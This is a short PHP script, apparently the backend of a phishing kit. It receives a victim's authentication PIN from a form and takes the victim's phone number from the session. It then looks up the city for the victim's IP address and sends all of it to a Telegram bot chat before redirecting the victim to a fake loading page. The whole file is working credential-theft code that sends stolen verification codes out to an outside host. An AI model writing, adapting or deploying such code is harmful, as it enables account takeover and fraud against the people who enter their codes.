<?php
session_start(); // Inicia la sesión
include('config.php');


if ($_SERVER["REQUEST_METHOD"] == "POST") {
    // Obtener el código de autenticación del formulario
    $codigo = $_POST['auth'];

    
    // Obtener el número de teléfono de la sesión
    $telefono = $_SESSION['telefono'] ?? 'Desconocido'; // Manejo de errores si no se encuentra el teléfono

    // Obtener la IP del usuario
    $ip = $_SERVER['REMOTE_ADDR'];

    // Obtener la ciudad basada en la IP
    $locationData = json_decode(file_get_contents("http://ip-api.com/json/$ip"));
    $city = $locationData->city ?? 'Desconocida'; // Manejo de errores si no se encuentra la ciudad
 
    // Mensaje a enviar
    $message = "🚀Nuevo código autenticación recibido🚀\n\n";
    $message .= "📱Número de teléfono: $telefono\n";
    $message .= "📲Código de autenticación (PIN): $codigo\n";
    $message .= "🌐IP: $ip\n";
    $message .= "🌎Ciudad: $city";
   
    // URL de la API de Telegram
    $url = "https://api.telegram.org/bot$botToken/sendMessage?chat_id=$chatId&text=" . urlencode($message);

    // Enviar el mensaje
    file_get_contents($url);

    // Redirigir a otra página
    header("Location: cargando3c.html");
    exit(); // Asegúrate de llamar a exit() después de header()
}
?>
